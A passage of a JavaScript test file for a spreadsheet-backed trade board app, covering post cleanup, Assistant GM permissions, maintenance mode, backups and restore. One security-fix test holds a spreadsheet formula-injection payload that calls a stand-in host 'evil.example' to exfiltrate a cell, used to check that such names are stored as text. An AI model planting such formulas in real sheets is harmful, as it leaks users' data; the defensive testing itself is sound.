  assert.deepEqual(d.players, [['@MV | Cam', 'Alpha', 'Nighthawks', 'Master', 'RSC7'], ['Court Jester', 'ArcFives', 'Jesters', 'Rival', 'RSC9']]);
  // left out: the unsigned GM, a free agent, and a player whose franchise is not on the Draft Board
  assert.ok(!/111|222|333/.test(JSON.stringify(d.players)));
});

test('getData still works when the contracts sheet cannot be read for players', () => {
  const w = world();                      // fake Contracts tab has only 3 columns
  assert.deepEqual(JSON.parse(w.api.getData(false)).players, []);
});

test('mentions: RSC ids -> Discord ids from the MMS tab, only when asked, junk ignored', () => {
  const w = world();
  const mms = w.contractsBook.getSheetByName('MMS').cells;
  mms[1][2] = '111111111111111111'; mms[3][2] = '333333333333333333';
  const out = (body, key = 'gas-key') => JSON.parse(w.api.doPost({ parameter: { key }, postData: { contents: JSON.stringify(body) } }).text);
  assert.deepEqual(out({ action: 'mentions', ids: ['RSC1', 'RSC3', 'NOPE', ''] }).mentions, { RSC1: '111111111111111111', RSC3: '333333333333333333' });
  assert.deepEqual(out({ action: 'mentions', ids: 'x' }).mentions, {});
  assert.equal(out({ action: 'mentions', ids: ['RSC1'] }, 'wrong').error, 'unauthorized');
  w.contractsBook.getSheetByName('MMS').cells[1][2] = '1.0001E+17';           // a damaged id is never returned
  assert.deepEqual(out({ action: 'mentions', ids: ['RSC1'] }).mentions, {});
});

// ---- cleanup of stale Trade Board posts ----------------------------------------------------------
// Draft Board fixture: Rival picks 1 Alpha, 2 ArcFives, 3 Alpha, 4 Alpha, 5 Alpha (keeper), 6 ArcFives; Master 1 Bravo, 2 Alpha.
const board = (w, list) => { w.tradeBlock.cells.length = 3; list.forEach((r) => w.tradeBlock.cells.push(r.map(String))); };
const left = (w) => rows(w).map((r) => r.slice(0, 7).join('|'));
const prune = (w) => w.api.pruneBoard_(false);

test('cleanup: a post whose pick is no longer owned is removed, owned ones stay, keeper-only counts as not owned', () => {
  const w = world();
  board(w, [
    ['Alpha', 'LTA', 'Rival', 2, '', '', ''],        // owns picks 3 and 4 in round 2: stays
    ['Alpha', 'LTD', 'Rival', 2, 3, 3, ''],          // owns pick 3: stays
    ['ArcFives', 'LTA', 'Rival', 2, 4, '', ''],      // pick 4 is Alpha now: removed
    ['Alpha', 'LTU', 'Rival', 3, '', '', ''],        // only a keeper left in round 3: removed
    ['Bravo', 'LTA', 'Rival', 1, '', '', ''],        // Bravo has no Rival picks: removed
    ['Bravo', 'LTA', 'Master', 1, 1, '', '']         // stays
  ]);
  const out = prune(w);
  assert.equal(out.removed.length, 3);
  assert.deepEqual(left(w), ['Alpha|LTA|Rival|2|||', 'Alpha|LTD|Rival|2|3|3|', 'Bravo|LTA|Master|1|1||']);
  assert.equal(JSON.parse(w.api.getData(false)).posts.length, 3);      // the board the page reads is updated too
  assert.equal(w.props.PRUNE_PICKS, '8');
});

test('cleanup: LTF goes only when it names a pick the GM now owns', () => {
  const w = world();
  board(w, [
    ['ArcFives', 'LTF', 'Rival', 1, 2, '', ''],      // ArcFives owns pick 2: removed
    ['Bravo', 'LTF', 'Rival', 1, 1, '', ''],         // pick 1 is Alpha: stays
    ['Alpha', 'LTF', 'Rival', 3, '', '', ''],        // round only: stays
    ['Alpha', 'LTF', 'Rival', 3, 5, '', '']          // Alpha owns pick 5: removed
  ]);
  assert.equal(prune(w).removed.length, 2);
  assert.deepEqual(left(w), ['Bravo|LTF|Rival|1|1||', 'Alpha|LTF|Rival|3|||']);
});

test('cleanup: Admin test rows, unknown tiers and unknown GMs are left alone', () => {
  const w = world();
  w.api.savePost_({ action: 'add', gm: 'Alpha', type: 'LTF', tier: 'Rival', round: 1, discordId: '444', roles: [ADMIN] });   // grows the sheet to the Posted by column
  Object.assign(w.tradeBlock.cells[3], { 1: 'LTA', 3: '7', 7: 'TEST admin1' });   // make it a leftover row from the old Test mode
  const testRow = rows(w)[0].slice();
  assert.match(String(testRow[7]), /^TEST/);
  w.tradeBlock.cells.push(['Alpha', 'LTA', 'Nope', '1', '', '', ''], ['Ghost', 'LTA', 'Rival', '1', '', '', '']);
  const before = rows(w).length;
  assert.equal(before, 3);
  assert.equal(prune(w).removed.length, 0);
  assert.equal(rows(w).length, 3);
});

test('cleanup: a post with bad data (blank round) is never removed', () => {
  const w = world();
  board(w, [['Alpha', 'LTA', 'Rival', '', '', '', '']]);
  assert.equal(prune(w).removed.length, 0);
});

test('cleanup: skips everything when Picks Data looks wrong (error cell, loading, empty)', () => {
  const stalePost = ['Bravo', 'LTA', 'Rival', 1, '', '', ''];
  let w = world(); board(w, [stalePost]);
  w.book.getSheetByName('Picks Data').cells[2][3] = '#REF!';
  assert.match(prune(w).aborted, /not readable/); assert.equal(left(w).length, 1);
  w = world(); board(w, [stalePost]);
  w.book.getSheetByName('Picks Data').cells[0][0] = 'Loading...';
  assert.match(prune(w).aborted, /not readable/); assert.equal(left(w).length, 1);
  w = world(); board(w, [stalePost]);
  w.book.getSheetByName('Picks Data').cells.length = 1;
  assert.match(prune(w).aborted, /not readable/); assert.equal(left(w).length, 1);
});

test('cleanup: skips when the two reads differ, or when there are far fewer picks than the last good run', () => {
  let w = world(); board(w, [['Bravo', 'LTA', 'Rival', 1, '', '', '']]);
  w.hooks.sleep = () => { w.book.getSheetByName('Picks Data').cells[1][5] = 'Bravo'; };   // a trade lands between the reads
  assert.match(prune(w).aborted, /changed between two reads/); assert.equal(left(w).length, 1);
  w = world(); board(w, [['Bravo', 'LTA', 'Rival', 1, '', '', '']]);
  w.props.PRUNE_PICKS = '100';
  assert.match(prune(w).aborted, /only 8 picks/); assert.equal(left(w).length, 1);
});

test('cleanup: skips when it would remove more than half of the posts (and more than 10)', () => {
  const w = world();
  const list = [];
  for (let i = 0; i < 12; i++) list.push(['Bravo', 'LTA', 'Rival', 1, '', '', '']);   // 12 stale posts
  list.push(['Alpha', 'LTA', 'Rival', 2, '', '', '']);
  board(w, list);
  assert.match(prune(w).aborted, /looks like a sheet problem/); assert.equal(left(w).length, 13);
  const few = world();
  board(few, [['Bravo', 'LTA', 'Rival', 1, '', '', ''], ['Bravo', 'LTA', 'Rival', 1, 2, '', '']]);   // 2 of 2 is fine: not more than 10
  assert.equal(prune(few).removed.length, 2);
});

test('cleanup: runs at most every 15 minutes, and from warmCache', () => {
  const w = world();
  board(w, [['Bravo', 'LTA', 'Rival', 1, '', '', '']]);
  assert.ok(w.api.maybePrune_());                    // first run
  assert.equal(left(w).length, 0);
  board(w, [['Bravo', 'LTA', 'Rival', 1, '', '', '']]);
  assert.equal(w.api.maybePrune_(), null);           // too soon
  assert.equal(left(w).length, 1);
  w.api.warmCache();                                 // still too soon
  assert.equal(left(w).length, 1);
  w.props.LAST_PRUNE = String(Date.now() - 16 * 60 * 1000);
  w.api.warmCache();                                 // 16 minutes later: the trigger does it
  assert.equal(left(w).length, 0);
});

test('cleanup: previewPrune logs what would go and deletes nothing', () => {
  const w = world();
  board(w, [['Bravo', 'LTA', 'Rival', 1, '', '', '']]);
  w.api.previewPrune();
  assert.equal(left(w).length, 1);
  assert.ok(w.Logger.lines.some((l) => /preview, nothing deleted/.test(l) && /Bravo LTA Rival round 1/.test(l)));
  assert.equal(w.props.PRUNE_PICKS, undefined);
});

// ---- manual Assistant GMs (Admin tab) ---------------------------------------------------------------
const AGM_ROLE = '400098106307248129';
const agmCall = (w, body, who = { discordId: '444', roles: [ADMIN], postedBy: 'admin1' }, key = 'gas-key') =>
  JSON.parse(w.api.doPost({ parameter: { key }, postData: { contents: JSON.stringify(Object.assign({}, who, body)) } }).text);
const ID1 = '555555555555555551', ID2 = '555555555555555552', ID3 = '555555555555555553';

test('manual AGM: an Admin lists a Discord ID with a franchise, and that person can then post for the franchise GM', () => {
  const w = world();
  assert.equal(w.api.resolveWho_(ID1, []).canPost, false);
  const out = agmCall(w, { action: 'agmadd', agmId: ID1, franchise: 'Art Club' });
  assert.deepEqual(out.agms.map((x) => [x.id, x.franchise, x.by]), [[ID1, 'Art Club', 'admin1']]);
  const who = w.api.resolveWho_(ID1, []);
  assert.equal(who.canPost, true); assert.equal(who.gm, 'Alpha'); assert.equal(who.franchise, 'Art Club'); assert.equal(who.how, 'agm'); assert.equal(who.admin, false);
  const post = JSON.parse(w.api.savePost_({ action: 'add', gm: 'Alpha', type: 'LTA', tier: 'Rival', round: 2, discordId: ID1, roles: [] }));
  assert.ok(!post.postError, post.postError);
  assert.match(w.api.resolveWho_(ID1, []).why, /^$/);
  const other = JSON.parse(w.api.savePost_({ action: 'add', gm: 'Bravo', type: 'LTA', tier: 'Master', round: 1, discordId: ID1, roles: [] }));
  assert.match(other.postError, /only post for Alpha/);
  assert.equal(w.book.getSheetByName('Manual AGMs').cells[1][0], ID1);       // stored as text, all digits kept
});

test('manual AGM: only the Admin role can list, add or remove', () => {
  const w = world();
  agmCall(w, { action: 'agmadd', agmId: ID1, franchise: 'Art Club' });
  for (const who of [{ discordId: '111', roles: [] }, { discordId: '111', roles: [AGM_ROLE] }, { discordId: ID1, roles: [] }]) {
    for (const body of [{ action: 'agmlist' }, { action: 'agmadd', agmId: ID2, franchise: 'Art Club' }, { action: 'agmdel', agmId: ID1 }]) {
      const out = agmCall(w, body, who);
      assert.match(out.postError || '', /Admins only/, JSON.stringify([who, body]));
    }
  }
  assert.equal(agmCall(w, { action: 'agmlist' }).agms.length, 1);       // nothing changed
  assert.equal(agmCall(w, { action: 'agmlist' }, undefined, 'wrong').error, 'unauthorized');
});

test('manual AGM: the id and franchise are checked', () => {
  const w = world();
  const add = (agmId, franchise) => agmCall(w, { action: 'agmadd', agmId, franchise });
  assert.match(add('12345', 'Art Club').postError, /17 to 19 digits/);
  assert.match(add('1.2345E+17', 'Art Club').postError, /17 to 19 digits/);
  assert.match(add(' ', 'Art Club').postError, /17 to 19 digits/);
  assert.match(add(ID1, 'Nowhere FC').postError, /Choose a franchise/);
  assert.match(add(ID1, '').postError, /Choose a franchise/);
  assert.equal(add(ID1, 'art club').agms[0].franchise, 'Art Club');      // saved with the Draft Board spelling
  assert.match(add(ID1, 'Buggin Out').postError, /already listed \(Art Club\)/);
  assert.equal(agmCall(w, { action: 'agmlist' }).agms.length, 1);
});

test('manual AGM: at most 2 per franchise; removing one frees a slot', () => {
  const w = world();
  const add = (agmId, franchise) => agmCall(w, { action: 'agmadd', agmId, franchise });
  assert.equal(add(ID1, 'Art Club').agms.length, 1);
  assert.equal(add(ID2, 'Art Club').agms.length, 2);
  assert.match(add(ID3, 'Art Club').postError, /already has 2 Assistant GMs/);
  assert.equal(add(ID3, 'Buggin Out').agms.length, 3);                  // another franchise is fine
  assert.deepEqual(agmCall(w, { action: 'agmdel', agmId: ID1 }).agms.map((x) => x.id), [ID2, ID3]);
  assert.equal(add(ID1, 'Art Club').agms.length, 3);
  assert.match(agmCall(w, { action: 'agmdel', agmId: '555555555555555599' }).postError, /not on the list/);
  assert.equal(w.api.resolveWho_(ID2, []).gm, 'Alpha');
  assert.equal(w.api.resolveWho_(ID3, []).gm, 'Bravo');
  agmCall(w, { action: 'agmdel', agmId: ID2 });
  assert.equal(w.api.resolveWho_(ID2, []).canPost, false);              // removed: no more access
});

test('manual AGM: a listed franchise that is no longer on the Draft Board cannot post, and says why', () => {
  const w = world();
  agmCall(w, { action: 'agmadd', agmId: ID1, franchise: 'Art Club' });
  w.book.getSheetByName('Manual AGMs').cells[1][1] = 'Renamed Club';
  const who = w.api.resolveWho_(ID1, []);
  assert.equal(who.canPost, false);
  assert.match(who.why, /Renamed Club.*not found on the Draft Board/);
});

test('manual AGM: GMs and role-based AGMs keep working, and a missing tab is fine', () => {
  const w = world();
  assert.equal(w.book.getSheetByName('Manual AGMs'), null);
  assert.equal(w.api.resolveWho_('111', []).gm, 'Alpha');                // a GM
  assert.equal(agmCall(w, { action: 'agmlist' }).agms.length, 0);
});

// ---- maintenance mode and backups (Admin tab) ---------------------------------------------------------
const GM1 = { discordId: '111', roles: [] };                          // Alpha
const mcall = (w, body, who) => agmCall(w, body, who || undefined);     // Admin by default
const addPost = (w, extra = {}) => JSON.parse(w.api.savePost_(Object.assign({ action: 'add', gm: 'Alpha', type: 'LTA', tier: 'Rival', round: 2 }, GM1, extra)));
const sheetOf = (w, n) => w.book.getSheetByName(n);

test('maintenance: off by default; the Worker can read the flag; only Admins can change it', () => {
  const w = world();
  assert.equal(mcall(w, { action: 'maint' }).maintenance, false);
  assert.equal(agmCall(w, { action: 'maint' }, undefined, 'wrong').error, 'unauthorized');
  for (const who of [GM1, { discordId: '111', roles: [AGM_ROLE] }, { discordId: '999', roles: [] }]) {
    for (const body of [{ action: 'maintset', on: true }, { action: 'backupnow' }, { action: 'adminstate' }, { action: 'restore', name: 'Backup x' }, { action: 'prunerun' }]) {
      assert.match(mcall(w, body, who).postError || '', /Admins only/, JSON.stringify([who, body]));
    }
  }
  assert.equal(mcall(w, { action: 'maint' }).maintenance, false);
  assert.equal(w.book.getSheets().filter((s) => s.getName().startsWith('Backup ')).length, 0);
});

test('maintenance: switching on blocks every save (GMs, test mode, Clear), keeps the data, reads still work, and takes a backup', () => {
  const w = world();
  assert.ok(!addPost(w).postError);
  const out = mcall(w, { action: 'maintset', on: true });
  assert.equal(out.maint.on, true); assert.equal(out.maint.by, 'admin1');
  assert.deepEqual(out.backups.map((b) => [b.reason, b.posts]), [['Maintenance switched on', 1]]);
  assert.equal(mcall(w, { action: 'maint' }).maintenance, true);
  assert.match(addPost(w, { round: 3 }).postError, /in maintenance/);
  assert.match(JSON.parse(w.api.savePost_(Object.assign({ action: 'clear', gm: '' }, { discordId: '444', roles: [ADMIN] }))).postError, /in maintenance/);
  assert.match(JSON.parse(w.api.savePost_({ action: 'add', test: true, gm: 'Alpha', type: 'LTA', tier: 'Rival', round: 7, discordId: '444', roles: [ADMIN] })).postError, /in maintenance/);
  assert.equal(rows(w).length, 1);                                       // nothing deleted
  assert.equal(JSON.parse(w.api.getData(false)).posts.length, 1);         // the board can still be read
  assert.equal(mcall(w, { action: 'maintset', on: true }).backups.length, 1);   // already on: no second backup
});

test('maintenance: switching off runs the cleanup first, clears the flag, and saves work again', () => {
  const w = world();
  mcall(w, { action: 'maintset', on: true });
  w.tradeBlock.cells.push(['Bravo', 'LTA', 'Rival', '1', '', '', '']);   // a trade processed meanwhile: Bravo no longer owns it
  w.tradeBlock.cells.push(['Alpha', 'LTA', 'Rival', '2', '', '', '']);   // still valid
  const out = mcall(w, { action: 'maintset', on: false });
  assert.equal(out.maint.on, false);
  assert.equal(out.prune.removed.length, 1); assert.match(out.prune.removed[0], /Bravo/);
  assert.deepEqual(left(w), ['Alpha|LTA|Rival|2|||']);
  assert.equal(mcall(w, { action: 'maint' }).maintenance, false);
  assert.ok(!addPost(w, { round: 1, tier: 'Master', gm: 'Alpha', type: 'LTF' }).postError);
});

test('maintenance: a cleanup that hits its safety stop is reported, the site still comes back, and "run anyway" removes the posts', () => {
  const w = world();
  mcall(w, { action: 'maintset', on: true });
  for (let i = 0; i < 12; i++) w.tradeBlock.cells.push(['Bravo', 'LTA', 'Rival', '1', '', '', '']);
  w.tradeBlock.cells.push(['Alpha', 'LTA', 'Rival', '2', '', '', '']);
  const off = mcall(w, { action: 'maintset', on: false });
  assert.equal(off.maint.on, false);
  assert.match(off.prune.aborted, /looks like a sheet problem/);
  assert.equal(left(w).length, 13);
  const forced = mcall(w, { action: 'prunerun', force: true });
  assert.equal(forced.prune.removed.length, 12);
  assert.equal(left(w).length, 1);
});

test('backup: holds posts, notes and manual AGMs as text; the newest 5 are kept; names stay unique', () => {
  const w = world();
  addPost(w);
  w.api.savePost_(Object.assign({ action: 'notes', gm: 'Alpha', text: '=1+1 open to offers' }, GM1));
  mcall(w, { action: 'agmadd', agmId: ID1, franchise: 'Art Club' });
  const first = mcall(w, { action: 'backupnow' });
  assert.deepEqual(first.backups.map((b) => [b.reason, b.by, b.posts, b.notes, b.agms]), [['Manual backup', 'admin1', 1, 1, 1]]);
  const sh = sheetOf(w, first.backups[0].name);
  assert.ok(sh.hidden);
  const all = sh.cells.map((r) => r.map(String));
  assert.deepEqual(all[1].slice(0, 6), ['post', 'Alpha', 'LTA', 'Rival', '2', '']);
  assert.equal(all[3][1], ID1);                                          // the 18-digit id is kept whole
  assert.ok(sh.log.some((l) => l[0] === 'fmt' && l[4] === '@'));
  const names = [first.backups[0].name];
  for (let i = 0; i < 6; i++) names.push(mcall(w, { action: 'backupnow' }).backups[0].name);
  assert.equal(new Set(names).size, 7);
  const kept = mcall(w, { action: 'adminstate' }).backups.map((b) => b.name);
  assert.deepEqual(kept, names.slice(2).reverse());                      // the newest 5, newest first
});

test('restore: needs maintenance on; puts back posts, notes and AGMs exactly; takes an undo backup; then cleans up', () => {
  const w = world();
  addPost(w);
  addPost(w, { round: 1, tier: 'Master', type: 'LTD', toRound: 1 });
  w.api.savePost_(Object.assign({ action: 'notes', gm: 'Alpha', text: '=1+1 open to offers' }, GM1));
  mcall(w, { action: 'agmadd', agmId: ID1, franchise: 'Art Club' });
  mcall(w, { action: 'agmadd', agmId: ID2, franchise: 'Buggin Out' });
  const before = { posts: rows(w).map((r) => r.slice(0, 7).join('|')), notes: JSON.parse(w.api.getData(false)).notes };
  const snap = mcall(w, { action: 'backupnow' }).backups[0].name;
  // wreck everything
  w.api.savePost_({ action: 'clear', gm: '', discordId: '444', roles: [ADMIN] });
  mcall(w, { action: 'agmdel', agmId: ID1 });
  assert.equal(rows(w).length, 0);
  assert.match(mcall(w, { action: 'restore', name: snap }).postError, /Switch maintenance mode on first/);
  mcall(w, { action: 'maintset', on: true });
  assert.match(mcall(w, { action: 'restore', name: 'Tier Settings' }).postError, /Choose a backup/);
  assert.match(mcall(w, { action: 'restore', name: 'Backup nope' }).postError, /not found/);
  const out = mcall(w, { action: 'restore', name: snap });
  assert.ok(!out.postError, out.postError);
  assert.deepEqual(rows(w).map((r) => r.slice(0, 7).join('|')), before.posts);
  assert.equal(typeof rows(w)[0][3], 'number');                         // round is a number again, not text
  assert.equal(JSON.parse(w.api.getData(false)).notes.Alpha, '=1+1 open to offers');
  assert.deepEqual(before.notes, JSON.parse(w.api.getData(false)).notes);
  assert.deepEqual(mcall(w, { action: 'agmlist' }).agms.map((x) => x.id), [ID1, ID2]);
  assert.ok(out.backups.some((b) => /^Before restoring/.test(b.reason)));
  assert.ok(out.backups.some((b) => b.name === snap), 'the restored backup is still there');
  assert.ok(out.prune && out.prune.aborted === '');
  assert.equal(mcall(w, { action: 'maint' }).maintenance, true);        // restore does not switch the site back on
});

test('restore: a post for a pick traded away since the backup is cleaned up straight after', () => {
  const w = world();
  w.tradeBlock.cells.push(['Bravo', 'LTA', 'Rival', '1', '', '', '']);   // Bravo has no Rival picks (it was valid when backed up)
  const snap = mcall(w, { action: 'backupnow' }).backups[0].name;
  w.tradeBlock.cells.length = 3;
  mcall(w, { action: 'maintset', on: true });
  const out = mcall(w, { action: 'restore', name: snap });
  assert.equal(out.prune.removed.length, 1);
  assert.equal(left(w).length, 0);
});

test('restore: a damaged backup changes nothing', () => {
  const w = world();
  addPost(w);
  const snap = mcall(w, { action: 'backupnow' }).backups[0].name;
  const sh = sheetOf(w, snap);
  sh.cells.splice(1, 1);                                                 // lose a row: the counts no longer match
  mcall(w, { action: 'maintset', on: true });
  const kept = rows(w).map((r) => r.join('|'));
  const out = mcall(w, { action: 'restore', name: snap });
  assert.match(out.postError, /looks damaged/);
  assert.deepEqual(rows(w).map((r) => r.join('|')), kept);
  assert.equal(w.book.getSheets().filter((s) => /Before restoring/.test(String(s.cells[0] && s.cells[0][1]))).length, 0);
});

test('backup: Clear takes a backup first, so it can be undone', () => {
  const w = world();
  addPost(w);
  w.api.savePost_({ action: 'clear', gm: '', discordId: '444', roles: [ADMIN], postedBy: 'admin1' });
  assert.equal(rows(w).length, 0);
  const b = mcall(w, { action: 'adminstate' }).backups;
  assert.deepEqual(b.map((x) => [x.reason, x.posts]), [['Before Clear (everyone)', 1]]);
});

test('maintenance: a damaged flag value still counts as on, and clearing it turns it off', () => {
  const w = world();
  w.props.MAINT = 'not json';                                            // damaged flag still counts as on, with no names
  assert.equal(mcall(w, { action: 'maint' }).maintenance, true);
  delete w.props.MAINT;
  assert.equal(mcall(w, { action: 'maint' }).maintenance, false);
});

// ---- maintenance owners ------------------------------------------------------------------------------
const OTHER_ADMIN = { discordId: '555', roles: [ADMIN], postedBy: 'otheradmin' };
test('maintenance owners: only the listed Discord ids can switch maintenance or restore; other Admins can still back up and look', () => {
  const w = world();
  assert.equal(mcall(w, { action: 'maintset', on: true }, OTHER_ADMIN).maint.on, true);   // no list yet: every Admin
  mcall(w, { action: 'maintset', on: false }, OTHER_ADMIN);
  w.props.MAINT_OWNERS = ' 444 , 888 ';
  assert.equal(mcall(w, { action: 'adminstate' }, OTHER_ADMIN).maintOwner, false);
  assert.equal(mcall(w, { action: 'adminstate' }).maintOwner, true);                       // 444 is listed
  assert.match(mcall(w, { action: 'maintset', on: true }, OTHER_ADMIN).postError, /maintenance owner/);
  assert.equal(mcall(w, { action: 'maint' }).maintenance, false);
  const n = mcall(w, { action: 'adminstate' }).backups.length;
  assert.equal(mcall(w, { action: 'backupnow' }, OTHER_ADMIN).backups.length, n + 1);
  assert.equal(mcall(w, { action: 'prunerun' }, OTHER_ADMIN).maint.on, false);
  assert.equal(mcall(w, { action: 'maintset', on: true }).maint.on, true);                  // an owner
  assert.match(mcall(w, { action: 'restore', name: mcall(w, { action: 'adminstate' }).backups[0].name }, OTHER_ADMIN).postError, /maintenance owner/);
  assert.match(mcall(w, { action: 'maintset', on: false }, OTHER_ADMIN).postError, /maintenance owner/);
  assert.equal(mcall(w, { action: 'maint' }).maintenance, true);                            // still on: the other Admin could not turn it off
  assert.equal(mcall(w, { action: 'maintset', on: false }).maint.on, false);
  assert.match(mcall(w, { action: 'maintset', on: true }, { discordId: '888', roles: [] }).postError, /Admins only/);   // listed but not an Admin
});

// ---- Assistant GMs checked against the contracts sheet ---------------------------------------------------
const addContract = (w, row) => { const sh = w.contractsBook.getSheetByName('Contracts'); sh.cells.push(row); sh.maxRows = sh.cells.length; };
const agmWorld = () => {
  const w = world();
  vm.runInContext('setupTabs()', w.ctx);
  const sh = w.book.getSheetByName('Franchise Roles');
  sh.cells[1] = ['Art Club', 'ROLE_ART']; sh.cells[2] = ['Buggin Out', 'ROLE_BUG'];
  return w;
};
const agmWho = (w, id, role = 'ROLE_ART') => w.api.resolveWho_(id, [w.AGM, role]);
const chkRows = (w) => { const s = w.book.getSheetByName('AGM Check'); return s ? s.cells.slice(1).filter((r) => r.length).map((r) => r.slice(0, 4).join('|')) : null; };

test('AGM check, report mode (the default): nobody is blocked; mismatches are listed once on the AGM Check tab', () => {
  const w = agmWorld();
  assert.equal(agmWho(w, '777').canPost, true);                      // not in the contracts sheet
  assert.equal(agmWho(w, '444').canPost, true);                      // in MMS, no contract
  addContract(w, ['RSC4', 'Some Staff', 'Buggin Out']); w.store.clear();
  assert.equal(agmWho(w, '444').canPost, true);                      // contracts say Buggin Out, role says Art Club
  assert.deepEqual(chkRows(w), ['777|Art Club|(none)|not-in-contracts', '444|Art Club|Buggin Out|other-franchise']);   // a repeat sighting updates the row
  agmWho(w, '777'); agmWho(w, '777');
  assert.equal(chkRows(w).length, 2);                                // the same person is not listed again
  w.store.clear(); agmWho(w, '777');
  assert.equal(chkRows(w).length, 2);                                // after the cache expires: last seen is updated, no new row
  const ok = agmWorld(); addContract(ok, ['RSC4', 'Some Staff', 'Art Club']);
  assert.equal(agmWho(ok, '444').canPost, true);
  assert.equal(chkRows(ok), null);                                   // a match is never reported
});

test('AGM check, enforce: a role without a matching contract cannot post and is told why; matches, GMs and the manual list are fine', () => {
  const w = agmWorld(); w.props.AGM_CHECK = 'enforce';
  const none = agmWho(w, '777');
  assert.equal(none.canPost, false); assert.match(none.why, /not found in the contracts sheet.*Manual AGMs/);
  const nocon = agmWho(w, '444');
  assert.equal(nocon.canPost, false); assert.match(nocon.why, /no contract for you on Art Club/);
  addContract(w, ['RSC4', 'Some Staff', 'Buggin Out']); w.store.clear();
  const other = agmWho(w, '444');
  assert.equal(other.canPost, false); assert.match(other.why, /has you on Buggin Out, not Art Club/);
  assert.equal(agmWho(w, '444', 'ROLE_BUG').canPost, true);          // same person, the franchise they really are on
  addContract(w, ['RSC4', 'Some Staff', 'Art Club']); w.store.clear();
  const both = agmWho(w, '444');
  assert.equal(both.canPost, true); assert.equal(both.gm, 'Alpha');  // a contract on the role's franchise is enough
  assert.equal(w.api.resolveWho_('111', []).how, 'gm');              // GMs are not affected
  const LONG = '777777777777777777';
  assert.equal(agmWho(w, LONG).canPost, false);                      // role only, no contract: blocked
  agmCall(w, { action: 'agmadd', agmId: LONG, franchise: 'Art Club' });   // listed by an Admin: no contract needed
  assert.equal(w.api.resolveWho_(LONG, []).canPost, true);
  assert.equal(agmWho(w, LONG).how, 'agm');
});

test('AGM check: off does nothing; enforce with an unreadable contracts sheet says so instead of guessing', () => {
  const off = agmWorld(); off.props.AGM_CHECK = 'off';
  assert.equal(agmWho(off, '777').canPost, true); assert.equal(chkRows(off), null);
  const enf = world({ noContractsLink: true });
  vm.runInContext('setupTabs()', enf.ctx);
  enf.book.getSheetByName('Franchise Roles').cells[1] = ['Art Club', 'ROLE_ART'];
  enf.props.AGM_CHECK = 'enforce';
  const who = enf.api.resolveWho_('777', [enf.AGM, 'ROLE_ART']);
  assert.equal(who.canPost, false); assert.match(who.why, /could not read the contracts sheet/);
  enf.props.AGM_CHECK = 'report';
  assert.equal(enf.api.resolveWho_('777', [enf.AGM, 'ROLE_ART']).canPost, true);
  assert.equal(chkRows(enf), null);                                  // an unreadable sheet is not a mismatch
});

test('maintenance: if the backup fails, maintenance is NOT left on and the Admin is told why', () => {
  const w = world();
  const real = w.book.insertSheet.bind(w.book);
  w.book.insertSheet = () => { throw new Error('Service error: Spreadsheets'); };
  const out = mcall(w, { action: 'maintset', on: true });
  assert.match(out.postError, /NOT switched on.*Service error/);
  assert.equal(mcall(w, { action: 'maint' }).maintenance, false);
  w.book.insertSheet = real;
  assert.equal(mcall(w, { action: 'maintset', on: true }).maint.on, true);
});

// ---- security review (C4) fixes ------------------------------------------------------------------
test('C4: a Discord name that looks like a formula is stored as text (Trade Board, paste, Manual AGMs, restore)', () => {
  const w = world();
  const evil = '=IMAGE("https://evil.example/x?"&A1)';
  assert.ok(!addPost(w, { postedBy: evil }).postError);
  assert.equal(rows(w)[0][7], "'" + evil);
  const pasted = JSON.parse(w.api.savePost_(Object.assign({ action: 'paste', gm: 'Alpha', postedBy: '+cmd', entries: [{ type: 'LTF', tier: 'Master', round: 1, pick: '', toRound: '', toPick: '' }] }, GM1)));
  assert.ok(!pasted.postError, pasted.postError);
  assert.ok(rows(w).some((r) => r[7] === "'+cmd"));
  agmCall(w, { action: 'agmadd', agmId: ID1, franchise: 'Art Club' }, { discordId: '444', roles: [ADMIN], postedBy: '@admin' });
  assert.equal(w.book.getSheetByName('Manual AGMs').cells[1][2], "'@admin");
  const snap = mcall(w, { action: 'backupnow' }).backups[0].name;
  w.book.getSheetByName(snap).cells[1][1] = '=HYPERLINK("x")';   // a hand-edited backup
  mcall(w, { action: 'maintset', on: true });
  assert.ok(!mcall(w, { action: 'restore', name: snap }).postError);
  assert.ok(rows(w).some((r) => r[0] === "'=HYPERLINK(\"x\")"));
  assert.match(addPost(w, { postedBy: 'x' }).postError, /in maintenance/);   // still in maintenance after the restore
});

test('C4: a normal name is stored unchanged', () => {
  const w = world();
  addPost(w, { postedBy: 'w.ntr' });
  assert.equal(rows(w)[0][7], 'w.ntr');
});

test('C4: "Run anyway" takes a backup first; a normal cleanup does not', () => {
  const w = world();
  mcall(w, { action: 'prunerun' });
  assert.equal(mcall(w, { action: 'adminstate' }).backups.length, 0);
  mcall(w, { action: 'prunerun', force: true });
  assert.deepEqual(mcall(w, { action: 'adminstate' }).backups.map((b) => b.reason), ['Before cleanup (run anyway)']);
});

test('C4: the newest "Maintenance switched on" backup is never rotated out', () => {
  const w = world();
  mcall(w, { action: 'maintset', on: true });
  mcall(w, { action: 'maintset', on: false });
  for (let i = 0; i < 7; i++) mcall(w, { action: 'backupnow' });
  const b = mcall(w, { action: 'adminstate' }).backups;
  assert.equal(b.length, 6);                                             // the newest 5, plus the kept restore point
  assert.equal(b.filter((x) => x.reason === 'Maintenance switched on').length, 1);
  mcall(w, { action: 'maintset', on: true });                            // a newer one: the old one may now go
  for (let i = 0; i < 5; i++) mcall(w, { action: 'backupnow' });
  const b2 = mcall(w, { action: 'adminstate' }).backups;
  assert.equal(b2.filter((x) => x.reason === 'Maintenance switched on').length, 1);
  assert.equal(b2.length, 6);
});

test('C4: error details from the maintenance actions go to Admins only', () => {
  const w = world();
  Object.defineProperty(w.props, 'MAINT', { get() { throw new Error('internal detail 123'); }, configurable: true, enumerable: true });
  const non = mcall(w, { action: 'maint' }, { discordId: '111', roles: [] });
  assert.match(non.postError, /^Could not read or write the sheet right now\.$/);
  const adm = mcall(w, { action: 'maint' });
  assert.match(adm.postError, /internal detail 123/);
});

// ---- Stale posts hidden at once; ?action=warm (the Worker's cron) ---------------------------------------
const STALE_BOARD = [
  ['Alpha', 'LTA', 'Rival', 2, '', '', ''],        // owns picks 3 and 4 in round 2: shown
  ['ArcFives', 'LTA', 'Rival', 2, 4, '', ''],      // pick 4 is Alpha's now: hidden
  ['Alpha', 'LTU', 'Rival', 3, '', '', ''],        // only a keeper left in round 3: hidden
  ['ArcFives', 'LTF', 'Rival', 1, 2, '', ''],      // ArcFives owns pick 2 now (got what it wanted): hidden
  ['Bravo', 'LTA', 'Master', 1, 1, '', '']         // shown
];
const shown = (d) => d.posts.map((p) => p.slice(0, 5).join('|'));

